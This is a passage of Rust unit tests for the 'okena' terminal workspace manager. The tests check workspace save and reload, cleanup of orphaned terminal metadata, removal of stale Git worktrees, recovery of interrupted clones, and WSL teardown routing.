            let data = make_workspace(vec![project], vec!["p1"], vec![]);
            let mut loaded = serde_json::from_str(&serde_json::to_string(&data).unwrap()).unwrap();
            validate_workspace_data(&mut loaded, false, SessionBackend::None);
            assert!(
                loaded.projects[0]
                    .layout
                    .as_ref()
                    .unwrap()
                    .pending_agent_resume()
                    .is_none()
            );
        }
    }

    #[test]
    fn workspace_with_folders_round_trips() {
        // Legacy `FolderData.collapsed` and top-level `project_widths` are
        // tombstoned on save (skip_serializing); per-window state lives on
        // `main_window.folder_collapsed` and `main_window.project_widths`.
        let mut data = make_workspace(
            vec![make_project("p1"), make_project("p2")],
            vec!["f1", "p1"],
            vec![FolderData {
                space_id: okena_core::spaces::default_space_id(),
                id: "f1".to_string(),
                name: "My Folder".to_string(),
                project_ids: vec!["p2".to_string()],
                folder_color: FolderColor::default(),
            }],
        );
        data.main_window
            .folder_collapsed
            .insert("f1".to_string(), true);
        data.main_window
            .project_widths
            .insert("p1".to_string(), 60.0);

        let json = serde_json::to_string(&data).unwrap();
        let deserialized: WorkspaceData = serde_json::from_str(&json).unwrap();
        assert_eq!(deserialized.folders.len(), 1);
        assert_eq!(deserialized.folders[0].name, "My Folder");
        assert_eq!(
            deserialized.main_window.folder_collapsed.get("f1"),
            Some(&true)
        );
        assert_eq!(
            deserialized.main_window.project_widths.get("p1"),
            Some(&60.0)
        );
    }

    #[test]
    fn a_closed_session_stays_closed_across_a_save_and_reload() {
        let mut closed = make_project("closed");
        closed.custom_session = Some("audit unwraps".to_string());
        closed.closed_at = Some(1_700_000_000_000);
        let mut open = make_project("open");
        open.custom_session = Some("write docs".to_string());
        let data = make_workspace(vec![closed, open], vec!["closed", "open"], vec![]);

        // What save writes, through what load runs.
        let saved = encode_workspace(&data).expect("encode");
        let migrated = migrate_legacy_json(&saved).expect("legacy migration succeeds");
        let mut reloaded = migrate_workspace(serde_json::from_str(&migrated).expect("parse"));
        validate_workspace_data(&mut reloaded, false, SessionBackend::None);

        let by_id = |id: &str| reloaded.projects.iter().find(|p| p.id == id).unwrap();
        assert_eq!(by_id("closed").closed_at, Some(1_700_000_000_000));
        assert!(by_id("closed").is_closed());
        assert_eq!(by_id("open").closed_at, None);
        // An open session writes no mark at all, so older builds read it as
        // they always did.
        assert!(!saved.contains("\"closed_at\": null"), "{saved}");
    }

    #[test]
    fn validate_cleans_orphaned_terminal_metadata() {
        let mut project = make_project("p1");
        project.layout = Some(LayoutNode::Terminal {
            terminal_id: Some("t1".to_string()),
            start_page: None,
            pending_agent_resume: None,
            minimized: false,
            detached: false,
            shell_type: okena_terminal::shell_config::ShellType::Default,
            zoom_level: 1.0,
            agent: false,
        });
        // t1 is in layout, t2 and t3 are orphaned
        project
            .terminal_names
            .insert("t1".to_string(), "Term 1".to_string());
        project
            .terminal_names
            .insert("t2".to_string(), "Term 2".to_string());
        project
            .terminal_names
            .insert("t3".to_string(), "Term 3".to_string());
        project.hidden_terminals.insert("t2".to_string(), true);

        let mut data = make_workspace(vec![project], vec!["p1"], vec![]);
        validate_workspace_data(&mut data, false, SessionBackend::None);

        assert!(data.projects[0].terminal_names.contains_key("t1"));
        assert!(!data.projects[0].terminal_names.contains_key("t2"));
        assert!(!data.projects[0].terminal_names.contains_key("t3"));
        assert!(!data.projects[0].hidden_terminals.contains_key("t2"));
    }

    #[test]
    fn validate_cleans_all_metadata_when_no_layout() {
        let mut project = make_project("p1");
        project.layout = None;
        project
            .terminal_names
            .insert("t1".to_string(), "Term 1".to_string());
        project
            .terminal_names
            .insert("t2".to_string(), "Term 2".to_string());

        let mut data = make_workspace(vec![project], vec!["p1"], vec![]);
        validate_workspace_data(&mut data, false, SessionBackend::None);

        assert!(data.projects[0].terminal_names.is_empty());
    }

    fn make_worktree_project(id: &str, parent_id: &str) -> ProjectData {
        let mut p = make_project(id);
        p.worktree_info = Some(crate::state::WorktreeMetadata {
            parent_project_id: parent_id.to_string(),
            color_override: None,
            custom_name: false,
            main_repo_path: "/tmp/repo".to_string(),
            worktree_path: format!("/tmp/worktrees/{}", id),
            branch_name: String::new(),
        });
        p
    }

    // === sync_worktrees ===

    #[test]
    fn sync_worktrees_cleans_up_stale_worktree_projects() {
        let mut wt_project = make_project("wt1");
        wt_project.path = "/nonexistent/path/that/does/not/exist".to_string();
        wt_project.worktree_info = Some(WorktreeMetadata {
            parent_project_id: "p1".to_string(),
            color_override: None,
            custom_name: false,
            main_repo_path: "/tmp/test".to_string(),
            worktree_path: String::new(),
            branch_name: "some-branch".to_string(),
        });

        let mut data = make_workspace(
            vec![make_project("p1"), wt_project],
            vec!["p1", "wt1"],
            vec![],
        );

        sync_worktrees(&mut data);

        // Stale worktree should be removed
        assert_eq!(data.projects.len(), 1);
        assert_eq!(data.projects[0].id, "p1");
        assert!(!data.project_order.contains(&"wt1".to_string()));
    }

    #[test]
    fn sync_worktrees_names_the_worktrees_it_removes() {
        // Startup tells the user from this list; a silent sweep is how an OOM
        // restart lost worktree terminals with no trace.
        let mut missing = make_worktree_project("wt-missing", "p1");
        missing.name = "feature-x".to_string();
        missing.path = format!("/nonexistent/okena-worktree-{}", uuid::Uuid::new_v4());
        if let Some(info) = missing.worktree_info.as_mut() {
            info.worktree_path = missing.path.clone();
        }
        let mut live = make_worktree_project("wt-live", "p1");
        live.path = std::env::temp_dir().to_string_lossy().into_owned();
        if let Some(info) = live.worktree_info.as_mut() {
            info.worktree_path = live.path.clone();
        }
        let mut interrupted_clone = make_project("clone");
        interrupted_clone.path = format!("/nonexistent/okena-clone-{}", uuid::Uuid::new_v4());
        interrupted_clone.is_creating = true;

        let mut data = make_workspace(
            vec![make_project("p1"), missing, live, interrupted_clone],
            vec!["p1", "wt-missing", "wt-live", "clone"],
            vec![],
        );

        let sweep = sync_worktrees(&mut data);

        assert_eq!(sweep.removed_worktrees, vec!["feature-x".to_string()]);
        assert!(data.projects.iter().any(|p| p.id == "wt-live"));
    }

    #[test]
    fn sync_worktrees_cleans_up_stale_worktree_from_folders() {
        let mut wt_project = make_project("wt1");
        wt_project.path = "/nonexistent/path".to_string();
        wt_project.worktree_info = Some(WorktreeMetadata {
            parent_project_id: "p1".to_string(),
            color_override: None,
            custom_name: false,
            main_repo_path: "/tmp/test".to_string(),
            worktree_path: String::new(),
            branch_name: "some-branch".to_string(),
        });

        let mut data = make_workspace(
            vec![make_project("p1"), wt_project],
            vec!["f1"],
            vec![FolderData {
                space_id: okena_core::spaces::default_space_id(),
                id: "f1".to_string(),
                name: "Folder".to_string(),
                project_ids: vec!["p1".to_string(), "wt1".to_string()],
                folder_color: FolderColor::default(),
            }],
        );

        sync_worktrees(&mut data);

        assert_eq!(data.folders[0].project_ids, vec!["p1".to_string()]);
    }

    #[test]
    fn sync_worktrees_preserves_existing_worktree_with_valid_path() {
        let mut wt_project = make_project("wt1");
        // Use a path that exists (temp dir)
        let tmp = std::env::temp_dir();
        wt_project.path = tmp.to_string_lossy().to_string();
        wt_project.worktree_info = Some(WorktreeMetadata {
            parent_project_id: "p1".to_string(),
            color_override: None,
            custom_name: false,
            main_repo_path: "/tmp/test".to_string(),
            worktree_path: String::new(),
            branch_name: "some-branch".to_string(),
        });

        let mut data = make_workspace(
            vec![make_project("p1"), wt_project],
            vec!["p1", "wt1"],
            vec![],
        );

        sync_worktrees(&mut data);

        // Should still have both projects
        assert_eq!(data.projects.len(), 2);
        assert!(data.project_order.contains(&"wt1".to_string()));
    }

    #[test]
    fn sync_worktrees_preserves_monorepo_worktree_when_project_subdir_is_missing() {
        // Through the saved bytes: a checkout root held only in memory proves
        // nothing, because startup reads what the encoder wrote.
        let checkout =
            std::env::temp_dir().join(format!("okena-monorepo-sync-{}", uuid::Uuid::new_v4()));
        std::fs::create_dir(&checkout).expect("create checkout root");
        let mut wt_project = make_project("wt1");
        wt_project.path = checkout
            .join("packages/missing")
            .to_string_lossy()
            .into_owned();
        wt_project.worktree_info = Some(WorktreeMetadata {
            parent_project_id: "p1".to_string(),
            color_override: None,
            custom_name: false,
            main_repo_path: "/tmp/test".to_string(),
            worktree_path: checkout.to_string_lossy().into_owned(),
            branch_name: "some-branch".to_string(),
        });
        let mut data = reload_saved(&make_workspace(
            vec![make_project("p1"), wt_project],
            vec!["p1", "wt1"],
            vec![],
        ));

        sync_worktrees(&mut data);

        assert!(data.projects.iter().any(|project| project.id == "wt1"));
        assert!(data.project_order.contains(&"wt1".to_string()));
        std::fs::remove_dir_all(checkout).expect("remove checkout root");
    }

    #[test]
    fn sync_worktrees_recovers_a_legacy_checkout_root_from_the_worktree_registry() {
        // Rows written while the root was not persisted carry only the package
        // subdirectory; Git's worktree registry gives the root back.
        let fixture = GitFixture::new();
        let repo = fixture.repo("main");
        let checkout = fixture.root.join("wt");
        fixture.add_worktree(&repo, "feature", &checkout);

        let mut parent = make_project("p1");
        parent.path = repo.to_string_lossy().into_owned();
        let mut wt_project = make_project("wt1");
        wt_project.path = checkout
            .join("packages/missing")
            .to_string_lossy()
            .into_owned();
        wt_project.worktree_info = Some(legacy_worktree_info("p1", &repo));
        let mut data = make_workspace(vec![parent, wt_project], vec!["p1", "wt1"], vec![]);

        sync_worktrees(&mut data);

        let wt = data
            .projects
            .iter()
            .find(|project| project.id == "wt1")
            .expect("legacy monorepo worktree kept");
        assert_eq!(
            Path::new(&wt.worktree_info.as_ref().unwrap().worktree_path),
            checkout
        );
    }

    #[test]
    fn legacy_recovery_refuses_the_neighbouring_checkout_of_a_deleted_worktree() {
        // A checkout nested inside a live worktree, deleted and pruned out of
        // the registry. Adopting the surviving neighbour as its root would make
        // the dead row permanently un-sweepable, and persist that mistake.
        let fixture = GitFixture::new();
        let repo = fixture.repo("main");
        let outer = fixture.root.join("outer");
        fixture.add_worktree(&repo, "outer-branch", &outer);
        let inner = outer.join("inner");
        fixture.add_worktree(&repo, "inner-branch", &inner);
        std::fs::remove_dir_all(&inner).expect("delete nested checkout");
        fixture.git(&["-C", fixture.path_str(&repo), "worktree", "prune"]);

        let mut parent = make_project("p1");
        parent.path = repo.to_string_lossy().into_owned();
        let mut outer_project = make_project("outer1");
        outer_project.path = outer.to_string_lossy().into_owned();
        outer_project.worktree_info = Some(legacy_worktree_info("p1", &repo));
        let mut inner_project = make_project("inner1");
        inner_project.path = inner.join("packages/app").to_string_lossy().into_owned();
        inner_project.worktree_info = Some(legacy_worktree_info("p1", &repo));
        let mut data = make_workspace(
            vec![parent, outer_project, inner_project],
            vec!["p1", "outer1", "inner1"],
            vec![],
        );

        sync_worktrees(&mut data);

        assert!(
            !data.projects.iter().any(|project| project.id == "inner1"),
            "a deleted checkout must stay sweepable"
        );
        let outer_row = data
            .projects
            .iter()
            .find(|project| project.id == "outer1")
            .expect("live worktree kept");
        assert_eq!(
            Path::new(&outer_row.worktree_info.as_ref().unwrap().worktree_path),
            outer
        );
    }

    #[test]
    fn registered_checkout_root_picks_the_deepest_registered_ancestor() {
        // A submodule is never in the registry, so a project inside one finds
        // no root at all rather than adopting the submodule directory.
        let registered = vec![PathBuf::from("/wt"), PathBuf::from("/wt/nested")];

        assert_eq!(
            registered_checkout_root(&registered, Path::new("/wt/packages/app")),
            Some(Path::new("/wt"))
        );
        assert_eq!(
            registered_checkout_root(&registered, Path::new("/wt/nested/packages/app")),
            Some(Path::new("/wt/nested"))
        );
        assert_eq!(
            registered_checkout_root(&registered, Path::new("/elsewhere/packages/app")),
            None
        );
        assert_eq!(registered_checkout_root(&[], Path::new("/wt/app")), None);
    }

    #[cfg(unix)]
    #[test]
    fn registered_checkout_root_matches_a_registered_root_behind_a_symlink() {
        // `git worktree add` records the checkout canonically, so a checkout
        // reached through a symlinked ancestor is registered under one spelling
        // and stored in the project row under another — the shape every macOS
        // path under /var has, where the registry says /private/var/…. Matching
        // by spelling alone finds nothing and the row silently loses its root.
        let fixture =
            std::env::temp_dir().join(format!("okena-wt-symlink-{}", uuid::Uuid::new_v4()));
        let actual = fixture.join("actual");
        let alias = fixture.join("alias");
        std::fs::create_dir_all(&actual).expect("create checkout directory");
        std::os::unix::fs::symlink(&actual, &alias).expect("create directory alias");
        let registered = vec![actual.canonicalize().expect("canonical checkout")];

        let project_path = alias.join("packages/app");
        assert_eq!(
            registered_checkout_root(&registered, &project_path),
            Some(alias.as_path()),
            "the root is found, and answered in the project's own spelling"
        );

        std::fs::remove_dir_all(&fixture).expect("remove symlink fixture");
    }

    #[test]
    fn sync_worktrees_seeds_layout_for_mid_create_worktree() {
        // Optimistic create registers a worktree with layout:None and the
        // is_creating marker before the git checkout; a daemon kill could persist
        // that. On reload, if the checkout dir now exists, seed a layout so it
        // opens a shell instead of hanging on the "Setting up worktree…"
        // placeholder — and clear the now-stale marker.
        let mut wt = make_project("wt1");
        wt.path = std::env::temp_dir().to_string_lossy().to_string();
        wt.layout = None;
        wt.is_creating = true;
        wt.worktree_info = Some(WorktreeMetadata {
            parent_project_id: "p1".to_string(),
            color_override: None,
            custom_name: false,
            main_repo_path: "/tmp/test".to_string(),
            worktree_path: String::new(),
            branch_name: "some-branch".to_string(),
        });

        let mut data = make_workspace(vec![make_project("p1"), wt], vec!["p1", "wt1"], vec![]);
        sync_worktrees(&mut data);

        let wt = data
            .projects
            .iter()
            .find(|p| p.id == "wt1")
            .expect("worktree kept");
        assert!(
            wt.layout.is_some(),
            "mid-create worktree with an existing dir gets a seeded layout"
        );
        assert!(
            !wt.is_creating,
            "the mid-create marker is cleared once the layout is seeded"
        );
    }

    /// Lay down what a finished `git clone` leaves: a repo whose HEAD resolves.
    fn init_checked_out_repo(path: &std::path::Path) {
        std::fs::create_dir_all(path).expect("create repo dir");
        let git = |args: &[&str]| {
            let status = std::process::Command::new("git")
                .arg("-C")
                .arg(path)
                .args(args)
                .output()
                .expect("run git");
            assert!(
                status.status.success(),
                "git {args:?}: {}",
                String::from_utf8_lossy(&status.stderr)
            );
        };
        git(&["init", "-q"]);
        git(&["config", "user.email", "t@example.com"]);
        git(&["config", "user.name", "t"]);
        std::fs::write(path.join("file.txt"), "a\n").expect("write file");
        git(&["add", "."]);
        git(&["-c", "commit.gpgsign=false", "commit", "-q", "-m", "seed"]);
    }

    #[test]
    fn sync_worktrees_finishes_mid_create_clone_when_target_exists() {
        let checkout =
            std::env::temp_dir().join(format!("okena-clone-recovery-{}", uuid::Uuid::new_v4()));
        init_checked_out_repo(&checkout);
        let mut clone = make_project("clone1");
        clone.path = checkout.to_string_lossy().into_owned();
        clone.layout = None;
        clone.is_creating = true;

        let mut data = make_workspace(vec![clone], vec!["clone1"], vec![]);
        sync_worktrees(&mut data);

        let clone = data
            .projects
            .iter()
            .find(|project| project.id == "clone1")
            .expect("completed clone kept");
        assert!(
            clone.layout.is_some(),
            "completed clone gets a terminal slot"
        );
        assert!(
            !clone.is_creating,
            "completed clone clears its stale marker"
        );
        std::fs::remove_dir_all(checkout).expect("remove clone target");
    }

    /// A clone killed mid-fetch leaves the directory behind with an unborn
    /// HEAD. Existence alone would promote that empty repo to a normal
    /// project, hiding a broken checkout behind a working-looking row.
    #[test]
    fn sync_worktrees_discards_a_clone_interrupted_mid_fetch() {
        let wreckage =
            std::env::temp_dir().join(format!("okena-partial-clone-{}", uuid::Uuid::new_v4()));
        std::fs::create_dir_all(&wreckage).expect("create clone target");
        let status = std::process::Command::new("git")
            .arg("-C")
            .arg(&wreckage)
            .args(["init", "-q"])
            .output()
            .expect("run git init");
        assert!(status.status.success());

        let mut clone = make_project("clone1");
        clone.path = wreckage.to_string_lossy().into_owned();
        clone.layout = None;
        clone.is_creating = true;

        let mut data = make_workspace(vec![clone], vec!["clone1"], vec![]);
        sync_worktrees(&mut data);

        assert!(
            data.projects.is_empty(),
            "a half-cloned repo is discarded, not finished"
        );
        assert!(data.project_order.is_empty());

        std::fs::remove_dir_all(wreckage).expect("remove clone target");
    }

    #[test]
    fn sync_worktrees_removes_mid_create_clone_when_target_is_missing() {
        let missing =
            std::env::temp_dir().join(format!("okena-missing-clone-{}", uuid::Uuid::new_v4()));
        let mut clone = make_project("clone1");
        clone.path = missing.to_string_lossy().into_owned();
        clone.layout = None;
        clone.is_creating = true;

        let mut data = make_workspace(vec![clone], vec!["clone1"], vec![]);
        data.main_window
            .hidden_project_ids
            .insert("clone1".to_string());
        sync_worktrees(&mut data);

        assert!(data.projects.is_empty());
        assert!(data.project_order.is_empty());
        assert!(!data.main_window.hidden_project_ids.contains("clone1"));
    }

    #[test]
    fn sync_worktrees_preserves_missing_plain_project_not_being_created() {
        let missing =
            std::env::temp_dir().join(format!("okena-missing-bookmark-{}", uuid::Uuid::new_v4()));
        let mut project = make_project("bookmark");
        project.path = missing.to_string_lossy().into_owned();
        project.layout = None;
        project.is_creating = false;

        let mut data = make_workspace(vec![project], vec!["bookmark"], vec![]);
        sync_worktrees(&mut data);

        assert!(data.projects.iter().any(|project| project.id == "bookmark"));
    }

    #[test]
    fn sync_worktrees_leaves_deliberate_bookmark_untouched() {
        // A worktree the user deliberately emptied (closed its last terminal ->
        // layout:None bookmark) has is_creating == false. The self-heal must NOT
        // seed a terminal for it, or every restart would silently un-bookmark it
        // and resurrect a shell. Only genuinely mid-create worktrees self-heal.
        let mut wt = make_project("wt1");
        wt.path = std::env::temp_dir().to_string_lossy().to_string();
        wt.layout = None;
        wt.is_creating = false;
        wt.worktree_info = Some(WorktreeMetadata {
            parent_project_id: "p1".to_string(),
            color_override: None,
            custom_name: false,
            main_repo_path: "/tmp/test".to_string(),
            worktree_path: String::new(),
            branch_name: "some-branch".to_string(),
        });

        let mut data = make_workspace(vec![make_project("p1"), wt], vec!["p1", "wt1"], vec![]);
        sync_worktrees(&mut data);

        let wt = data
            .projects
            .iter()
            .find(|p| p.id == "wt1")
            .expect("bookmark kept");
        assert!(
            wt.layout.is_none(),
            "a deliberate bookmark (is_creating false) keeps layout None"
        );
    }

    #[test]
    fn sync_worktrees_scrubs_parent_worktree_ids_on_stale_removal() {
        let mut parent = make_project("p1");
        parent.worktree_ids = vec!["wt1".to_string()];
        let mut wt = make_project("wt1");
        wt.path = "/nonexistent/okena-stale/xyz".to_string(); // stale → removed
        wt.worktree_info = Some(WorktreeMetadata {
            parent_project_id: "p1".to_string(),
            color_override: None,
            custom_name: false,
            main_repo_path: "/tmp/test".to_string(),
            worktree_path: String::new(),
            branch_name: "b".to_string(),
        });
        wt.layout = Some(LayoutNode::Terminal {
            terminal_id: Some("stale-layout".to_string()),
            start_page: None,
            pending_agent_resume: None,
            minimized: false,
            detached: false,
            shell_type: Default::default(),
            zoom_level: 1.0,
            agent: false,
        });
        wt.service_terminals
            .insert("service".to_string(), "stale-service".to_string());
        wt.hook_terminals.insert(
            "stale-hook".to_string(),
            crate::state::HookTerminalEntry {
                label: "hook".to_string(),
                status: HookTerminalStatus::Succeeded,
                hook_type: "on_project_open".to_string(),
                command: "echo hook".to_string(),
                cwd: "/tmp".to_string(),
                finished_at: None,
            },
        );

        let mut data = make_workspace(vec![parent, wt], vec!["p1", "wt1"], vec![]);
        let stale_terminal_ids = sync_worktrees(&mut data).stale_terminal_ids;

        let p1 = data.projects.iter().find(|p| p.id == "p1").unwrap();
        assert!(
            p1.worktree_ids.is_empty(),
            "stale worktree id scrubbed from parent.worktree_ids"
        );
        assert!(
            !data.projects.iter().any(|p| p.id == "wt1"),
            "stale worktree removed"
        );
        assert_eq!(
            stale_terminal_ids,
            vec![
                "stale-hook".to_string(),
                "stale-layout".to_string(),
                "stale-service".to_string(),
            ],
            "discarded ownership survives long enough for startup cleanup"
        );
    }

    #[cfg(windows)]
    #[test]
    fn stale_session_descriptor_keeps_wsl_distro_and_resolved_backend() {
        let route = teardown_route(
            &ShellType::Wsl {
                distro: Some("Ubuntu".to_string()),
            },
            None,
            &ShellType::Default,
            SessionBackend::None,
        );

        assert_eq!(
            route,
            TerminalTeardownRoute::Wsl {
                distro: Some("Ubuntu".to_string()),
                backend: okena_terminal::session_backend::ResolvedBackend::None,
            }
        );
    }

    #[cfg(windows)]
    #[test]
    fn stale_cleanup_routes_only_layout_terminals_through_wsl() {
        let mut worktree = make_project("wt1");
        worktree.path = format!("Z:\\missing-okena-worktree-{}", uuid::Uuid::new_v4());
        worktree.worktree_info = Some(WorktreeMetadata {
            parent_project_id: "p1".to_string(),
            color_override: None,
            custom_name: false,
            main_repo_path: "C:\\repo".to_string(),
            worktree_path: worktree.path.clone(),
            branch_name: "feature".to_string(),
        });
        worktree.default_shell = Some(ShellType::Wsl {
            distro: Some("Ubuntu".to_string()),
        });
        worktree.layout = Some(LayoutNode::Terminal {
            terminal_id: Some("layout".to_string()),
            start_page: None,
            pending_agent_resume: None,
            minimized: false,
            detached: false,
            shell_type: ShellType::Default,
            zoom_level: 1.0,
            agent: false,
        });
        worktree
            .service_terminals
            .insert("web".to_string(), "service".to_string());
        worktree.hook_terminals.insert(
            "hook".to_string(),
            crate::state::HookTerminalEntry {
                label: "hook".to_string(),
                status: HookTerminalStatus::Succeeded,
                hook_type: "on_project_open".to_string(),
                command: "echo hook".to_string(),
                cwd: "C:\\repo".to_string(),
                finished_at: None,
            },
        );
        let mut data = make_workspace(
            vec![make_project("p1"), worktree],
            vec!["p1", "wt1"],
            vec![],
        );

        let stale =
            sync_worktrees_with_backend_and_shell(&mut data, SessionBackend::None, &ShellType::Cmd)
                .stale_terminal_ids;
        let route = |id: &str| {
            stale
                .iter()
                .find(|session| session.terminal_id == id)
                .map(|session| session.route.clone())
                .expect("stale descriptor")
        };

        assert!(matches!(route("layout"), TerminalTeardownRoute::Wsl { .. }));
        assert_eq!(route("service"), TerminalTeardownRoute::Host);
        assert_eq!(route("hook"), TerminalTeardownRoute::Host);
    }

    #[cfg(windows)]
    #[test]
    fn stale_default_layout_uses_transient_global_wsl_route() {
        let mut worktree = make_project("wt1");
        worktree.path = format!("Z:\\missing-okena-worktree-{}", uuid::Uuid::new_v4());
        worktree.worktree_info = Some(WorktreeMetadata {
            parent_project_id: "p1".to_string(),
            color_override: None,
            custom_name: false,
            main_repo_path: "C:\\repo".to_string(),
            worktree_path: worktree.path.clone(),
            branch_name: "feature".to_string(),
        });
        worktree.layout = Some(LayoutNode::Terminal {
            terminal_id: Some("layout".to_string()),
            start_page: None,
            pending_agent_resume: None,
            minimized: false,
            detached: false,
            shell_type: ShellType::Default,
            zoom_level: 1.0,
            agent: false,
        });
        let mut data = make_workspace(
            vec![make_project("p1"), worktree],
            vec!["p1", "wt1"],
            vec![],
        );

        let stale = sync_worktrees_with_backend_and_shell(
            &mut data,
            SessionBackend::None,
            &ShellType::Wsl {
                distro: Some("Debian".to_string()),
            },
        )
        .stale_terminal_ids;

        assert!(matches!(
            stale.as_slice(),
            [TerminalSessionTeardown {
                terminal_id,
                route: TerminalTeardownRoute::Wsl {
                    distro: Some(distro),
                    ..
                },
            }] if terminal_id == "layout" && distro == "Debian"
        ));
    }

    // === validate_workspace_data worktree migration ===

    #[test]
    fn validate_populates_worktree_ids_from_worktree_info() {
        // Simulate old data: worktrees in project_order, parent has empty worktree_ids
        let mut data = make_workspace(
            vec![
                make_project("parent"),
                make_worktree_project("wt1", "parent"),
                make_worktree_project("wt2", "parent"),
            ],
            vec!["parent", "wt1", "wt2"],
            vec![],
        );
        validate_workspace_data(&mut data, false, SessionBackend::None);

        // Parent should now have worktree_ids populated
        let parent = data.projects.iter().find(|p| p.id == "parent").unwrap();
        assert_eq!(
            parent.worktree_ids,
            vec!["wt1".to_string(), "wt2".to_string()]
        );
    }

    #[test]
    fn validate_removes_worktrees_from_project_order() {
        let mut data = make_workspace(
            vec![
                make_project("parent"),
                make_worktree_project("wt1", "parent"),
            ],
            vec!["parent", "wt1"],
            vec![],
        );
        validate_workspace_data(&mut data, false, SessionBackend::None);

        // wt1 should be removed from project_order (lives in parent.worktree_ids now)
        assert!(!data.project_order.contains(&"wt1".to_string()));
        assert!(data.project_order.contains(&"parent".to_string()));
    }

    #[test]
    fn validate_removes_worktrees_from_folder_project_ids() {
        let mut data = make_workspace(
            vec![
                make_project("parent"),
                make_worktree_project("wt1", "parent"),
            ],
            vec!["f1"],
            vec![FolderData {
                space_id: okena_core::spaces::default_space_id(),
                id: "f1".to_string(),
                name: "Folder".to_string(),
                project_ids: vec!["parent".to_string(), "wt1".to_string()],
                folder_color: FolderColor::default(),
            }],
        );
        validate_workspace_data(&mut data, false, SessionBackend::None);

        // wt1 should be removed from folder's project_ids
        assert_eq!(data.folders[0].project_ids, vec!["parent".to_string()]);
    }

    #[test]
    fn validate_preserves_existing_worktree_ids() {
        // Parent already has worktree_ids set — migration should not overwrite
        let mut parent = make_project("parent");
        parent.worktree_ids = vec!["wt2".to_string(), "wt1".to_string()]; // custom order
        let mut data = make_workspace(
            vec![
                parent,
                make_worktree_project("wt1", "parent"),
                make_worktree_project("wt2", "parent"),
            ],
            vec!["parent"],
            vec![],
        );
        validate_workspace_data(&mut data, false, SessionBackend::None);

        let parent = data.projects.iter().find(|p| p.id == "parent").unwrap();
        // Should preserve existing order, not overwrite
        assert_eq!(
            parent.worktree_ids,
            vec!["wt2".to_string(), "wt1".to_string()]
        );
    }
}
